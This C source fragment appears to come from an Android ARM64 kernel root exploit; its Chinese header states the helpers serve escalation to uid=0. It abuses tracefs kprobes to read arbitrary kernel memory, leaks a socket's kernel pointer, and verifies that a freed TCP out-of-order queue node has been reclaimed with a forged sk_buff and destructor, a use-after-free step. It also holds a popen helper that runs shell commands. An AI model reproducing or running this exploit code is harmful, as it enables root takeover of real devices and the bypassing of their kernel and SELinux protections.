/* 143204 窗口辅助（9.720）：只保留 kread_addrs / stageb_verify_reclaim / dump_cmd 这类
 * 提权到 uid=0 所需的只读与诊断辅助。原 99490 late-load 的 gateleak、kallsyms
 * 构建、挂载命名空间、manager/ksud 解析与模块装载全部移除；注册和恢复 enforcing
 * 由统一 finalizer（stage/ek_finalize.sh）完成。 */

#include <dirent.h>

#define TRACE_ROOT             "/sys/kernel/tracing"
#define MANAGER_PKG_DEFAULT    "me.yuki.fina"
#define KSYMS_RAW_PATH         "/data/local/tmp/ksyms_raw.txt"
#define KSYMS_LIVE_PATH        "/data/local/tmp/ksyms_live.txt"
#define KPTR_DUMMY_PATH        "/data/local/tmp/kptr_dummy"
#define ARM64_SYS_UNSHARE      97L
#define ARM64_SYS_MOUNT        40L
#define ARM64_SYS_FINIT        273L
#define MS_BIND_               0x1000UL
#define MS_PRIVATE_REC_        (0x4000UL | 0x40000UL)


static int tf_write(const char *path, const char *text)
{
    int fd = open(path, O_WRONLY);
    size_t len = strlen(text);
    ssize_t n;
    int rc = 0;

    if (fd < 0)
        return -errno;
    n = write(fd, text, len);
    if (n != (ssize_t)len)
        rc = -EIO;
    close(fd);
    return rc;
}

static void tf_trunc(const char *path)
{
    int fd = open(path, O_WRONLY | O_TRUNC);

    if (fd >= 0)
        close(fd);
}

static char *tf_read_all(const char *path, size_t *len_out)
{
    int fd = open(path, O_RDONLY);
    size_t cap = 1U << 20, len = 0;
    char *buf;

    if (fd < 0)
        return NULL;
    buf = malloc(cap);
    if (!buf) {
        close(fd);
        return NULL;
    }
    for (;;) {
        ssize_t n;

        if (len + 1 >= cap)
            break;
        n = read(fd, buf + len, cap - len - 1);
        if (n <= 0)
            break;
        len += (size_t)n;
    }
    close(fd);
    buf[len] = 0;
    if (len_out)
        *len_out = len;
    return buf;
}

static uint64_t trace_hex(const char *line, const char *key)
{
    const char *p = strstr(line, key);

    if (!p)
        return 0;
    return strtoull(p + strlen(key), NULL, 16);
}

/* Find the trace record line that mentions `needle` and has key w0=. */
static char *find_trace_line(char *text, const char *needle)
{
    char *line = text;

    while (line && *line) {
        char *nl = strchr(line, '\n');
        char *end = nl ? nl : line + strlen(line);
        char save = *end;

        *end = 0;
        if (strstr(line, needle) && strstr(line, "w0=")) {
            *end = save;
            return line;
        }
        *end = save;
        if (!nl)
            break;
        line = nl + 1;
    }
    return NULL;
}

/* 99490 GATELEAK: kprobe module_sect_read, read hooks_defend's .data
 * section attribute to trigger, fetch $arg2 (kobj) and the gate word
 * value at kobj - phle_kobj_delta (profile). */
static int kread_addrs(const uint64_t *addrs, int n, uint64_t *out)
{
    static unsigned int seq;
    char name[32], needle[40], spec[1024], path[256];
    int i, len, got = 0, attempt;

    if (n < 1 || n > 8)
        return -1;
    seq++;
    snprintf(name, sizeof(name), "rd%u", seq);
    snprintf(needle, sizeof(needle), "%s:", name);
    len = snprintf(spec, sizeof(spec), "p:%s capable", name);
    for (i = 0; i < n; i++)
        len += snprintf(spec + len, sizeof(spec) - (size_t)len,
                        " w%d=@0x%llx", i, (unsigned long long)addrs[i]);
    snprintf(spec + len, sizeof(spec) - (size_t)len, "\n");
    snprintf(path, sizeof(path), "-:kprobes/%s\n", name);
    tf_write(TRACE_ROOT "/kprobe_events", path);
    if (tf_write(TRACE_ROOT "/kprobe_events", spec) != 0) {
        sb_log("[*] kread: probe write failed\n");
        return -1;
    }
    snprintf(path, sizeof(path), TRACE_ROOT "/events/kprobes/%s/enable",
             name);
    tf_write(path, "1\n");
    tf_trunc(TRACE_ROOT "/trace");
    tf_write(TRACE_ROOT "/tracing_on", "1\n");
    for (attempt = 0; attempt < 4 && !got; attempt++) {
        char *buf;

        (void)syscall(ARM64_SYS_FINIT, -1L, "", 0L);
        usleep(3000);
        tf_write(TRACE_ROOT "/tracing_on", "0\n");
        buf = tf_read_all(TRACE_ROOT "/trace", NULL);
        if (buf) {
            char *line = find_trace_line(buf, needle);

            if (line) {
                char key[16];
                int ok = 1;

                for (i = 0; i < n; i++) {
                    snprintf(key, sizeof(key), "w%d=", i);
                    if (!strstr(line, key)) {
                        ok = 0;
                        break;
                    }
                    out[i] = trace_hex(line, key);
                }
                got = ok;
            }
            free(buf);
        }
        if (!got)
            tf_write(TRACE_ROOT "/tracing_on", "1\n");
    }
    tf_write(TRACE_ROOT "/tracing_on", "0\n");
    snprintf(path, sizeof(path), TRACE_ROOT "/events/kprobes/%s/enable",
             name);
    tf_write(path, "0\n");
    snprintf(path, sizeof(path), "-:%s\n", name);
    tf_write(TRACE_ROOT "/kprobe_events", path);
    return got ? 0 : -1;
}

/* Fetch a socket's `struct sock *` by probing tcp_getsockopt and issuing
 * one TCP_INFO getsockopt on the descriptor. */
static int kprobe_tcp_sk(int fd, uint64_t *sk_out)
{
    const char *kp = TRACE_ROOT "/kprobe_events";
    char filt[64];
    uint64_t sk = 0;
    int attempt;

    tf_write(kp, "-:kprobes/gsk\n");
    if (tf_write(kp, "p:gsk tcp_getsockopt sk=$arg1:x64\n") != 0) {
        sb_log("[*] verify: sk probe write errno=%d\n", errno);
        return -1;
    }
    snprintf(filt, sizeof(filt), "common_pid == %d\n", (int)getpid());
    tf_write(TRACE_ROOT "/events/kprobes/gsk/filter", filt);
    tf_write(TRACE_ROOT "/events/kprobes/gsk/enable", "1\n");
    for (attempt = 0; attempt < 3 && !sk; attempt++) {
        struct tcp_info info;
        socklen_t len = sizeof(info);
        char *buf;

        tf_trunc(TRACE_ROOT "/trace");
        tf_write(TRACE_ROOT "/tracing_on", "1\n");
        memset(&info, 0, sizeof(info));
        (void)getsockopt(fd, IPPROTO_TCP, TCP_INFO, &info, &len);
        usleep(2000);
        tf_write(TRACE_ROOT "/tracing_on", "0\n");
        buf = tf_read_all(TRACE_ROOT "/trace", NULL);
        if (buf) {
            char *line = strstr(buf, "gsk:");

            while (line) {
                char *beg = line;

                while (beg > buf && beg[-1] != '\n')
                    beg--;
                sk = trace_hex(beg, "sk=");
                if (sk)
                    break;
                line = strstr(line + 4, "gsk:");
            }
            free(buf);
        }
    }
    tf_write(TRACE_ROOT "/events/kprobes/gsk/enable", "0\n");
    tf_write(kp, "-:gsk\n");
    if (!sk)
        return -1;
    *sk_out = sk;
    return 0;
}

/* Pre-purge reclaim check: read the victim's out_of_order_queue rb_node
 * (tcp_sock + tcp_ooo_queue_off) and confirm the stale node carries our
 * fake sk_buff (single-node tree, parent_color=3, sk, destructor,
 * truesize/users). */
static int stageb_verify_reclaim(struct stage_b *st, uint64_t target,
                                 uint32_t delta)
{
    uint64_t sk = 0, root = 0, v[6], addrs[6];

    if (kprobe_tcp_sk(st->race.victim_fd, &sk) != 0 || !sk) {
        sb_log("[*] SB verify: sk probe failed\n");
        return 0;
    }
    addrs[0] = sk + g_prof.tcp_ooo_queue_off;
    if (kread_addrs(addrs, 1, &root) != 0) {
        sb_log("[*] SB verify: root kread failed\n");
        return 0;
    }
    if (!root) {
        sb_log("[*] SB verify: ooo root null\n");
        return 0;
    }
    addrs[0] = root;
    addrs[1] = root + 0x08U; /* rb_node.rb_right */
    addrs[2] = root + 0x10U; /* rb_node.rb_left */
    addrs[3] = root + g_prof.skb_sk_off;
    addrs[4] = root + g_prof.skb_destructor_off;
    addrs[5] = root + g_prof.skb_truesize_off;
    if (kread_addrs(addrs, 6, v) != 0) {
        sb_log("[*] SB verify: field kread failed\n");
        return 0;
    }
    if (v[0] == 3U && v[1] == 0U && v[2] == 0U &&
        v[3] == target - g_prof.sk_omem_alloc_off &&
        v[4] == g_prof.sym_sock_ofree + st->slide &&
        v[5] == ((UINT64_C(1) << 32) | (uint64_t)delta))
        return 1;
    sb_log("[*] SB verify: node not fake root=%#" PRIx64 " f=%#" PRIx64
           " %#" PRIx64 " %#" PRIx64 " %#" PRIx64 " %#" PRIx64 " %#" PRIx64
           "\n", root, v[0], v[1], v[2], v[3], v[4], v[5]);
    return 0;
}

static void dump_cmd(const char *tag, const char *cmd)
{
    FILE *pp = popen(cmd, "r");
    char line[1024];

    if (!pp) {
        sb_log("%s(popen failed: %s)\n", tag, cmd);
        return;
    }
    while (fgets(line, sizeof(line), pp)) {
        size_t n = strlen(line);

        while (n && (line[n - 1] == '\n' || line[n - 1] == '\r'))
            line[--n] = 0;
        sb_log("%s%s\n", tag, line);
    }
    pclose(pp);
}

